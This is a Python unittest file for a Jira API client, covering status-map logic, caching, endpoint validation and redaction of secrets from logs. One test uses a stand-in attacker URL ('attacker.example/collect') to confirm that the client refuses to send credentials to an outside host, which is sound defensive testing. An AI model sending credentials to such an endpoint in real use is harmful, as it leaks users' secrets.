import io
import unittest
import sys
import os
from unittest.mock import MagicMock, patch

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from jira.client import JiraAPIError, JiraClient, get_status_map

class DummyClient:
    def __init__(self, responses=None, raise_on=None):
        self.responses = responses or {}
        self.raise_on = raise_on or set()
        self.calls = []

    def call(self, method, endpoint, payload=None, query_params=None):
        self.calls.append((method, endpoint))
        if endpoint in self.raise_on:
            raise Exception("API Error")
        return self.responses.get(endpoint, [])

class TestGetStatusMap(unittest.TestCase):
    def test_project_statuses(self):
        client = DummyClient(responses={
            "rest/api/3/project/PROJ/statuses": [
                {
                    "name": "Task",
                    "statuses": [
                        {"name": "To Do", "statusCategory": {"name": "To Do"}},
                        {"name": "In Progress", "statusCategory": {"name": "In Progress"}}
                    ]
                },
                {
                    "name": "Bug",
                    "statuses": [
                        {"name": "To Do", "statusCategory": {"name": "To Do"}},
                        {"name": "Done", "statusCategory": {"name": "Done"}}
                    ]
                }
            ]
        })

        mapping = get_status_map(client, "PROJ")
        self.assertEqual(mapping, {
            "To Do": "To Do",
            "In Progress": "In Progress",
            "Done": "Done"
        })

    def test_project_statuses_fallback(self):
        client = DummyClient(
            responses={
                "rest/api/3/status": [
                    {"name": "Backlog", "statusCategory": {"name": "To Do"}},
                    {"name": "Closed", "statusCategory": {"name": "Done"}}
                ]
            },
            raise_on={"rest/api/3/project/FAIL/statuses"}
        )

        mapping = get_status_map(client, "FAIL")
        self.assertEqual(mapping, {
            "Backlog": "To Do",
            "Closed": "Done"
        })

    def test_global_statuses(self):
        client = DummyClient(responses={
            "rest/api/3/status": [
                {"name": "Open", "statusCategory": {"name": "To Do"}},
                {"name": "Resolved", "statusCategory": {"name": "Done"}}
            ]
        })

        mapping = get_status_map(client)
        self.assertEqual(mapping, {
            "Open": "To Do",
            "Resolved": "Done"
        })

    def test_missing_or_none_status_category(self):
        client = DummyClient(responses={
            "rest/api/3/project/PROJ/statuses": [
                {
                    "name": "Task",
                    "statuses": [
                        {"name": "Draft"},
                        {"name": "Review", "statusCategory": None}
                    ]
                }
            ]
        })

        mapping = get_status_map(client, "PROJ")
        self.assertEqual(mapping, {
            "Draft": None,
            "Review": None
        })

    def test_status_map_caching(self):
        client = DummyClient(responses={
            "rest/api/3/project/CACHE_PROJ/statuses": [
                {
                    "name": "Task",
                    "statuses": [
                        {"name": "In Progress", "statusCategory": {"name": "In Progress"}}
                    ]
                }
            ]
        })

        mapping1 = get_status_map(client, "CACHE_PROJ")
        mapping2 = get_status_map(client, "CACHE_PROJ")

        self.assertEqual(mapping1, {"In Progress": "In Progress"})
        self.assertEqual(mapping2, {"In Progress": "In Progress"})
        self.assertEqual(len(client.calls), 1)

class TestJiraClient(unittest.TestCase):
    def test_rejects_absolute_endpoint_before_sending_credentials(self):
        client = JiraClient("https://jira.example", "user", "token")

        with patch("jira.client.urlopen") as urlopen:
            with self.assertRaises(JiraAPIError):
                client.call("GET", "https://attacker.example/collect")

        urlopen.assert_not_called()

    def test_verbose_logging_redacts_base_url_and_secret_token(self):
        client = JiraClient("https://user:pass@jira.example", "u", "secret-tok", verbose=True)
        fake_response = MagicMock()
        fake_response.getcode.return_value = 200
        fake_response.read.return_value = b"{}"
        fake_response.__enter__.return_value = fake_response

        with patch("jira.client.urlopen", return_value=fake_response), \
             patch("sys.stderr", new_callable=io.StringIO) as err_buf:
            res = client.call("GET", "rest/api/3/myself")

        self.assertEqual(res, {})
        stderr_text = err_buf.getvalue()
        self.assertIn("Request: GET /rest/api/3/myself", stderr_text)
        self.assertNotIn("user:pass", stderr_text)
        self.assertNotIn("jira.example", stderr_text)
        self.assertNotIn("secret-tok", stderr_text)

if __name__ == "__main__":
    unittest.main()
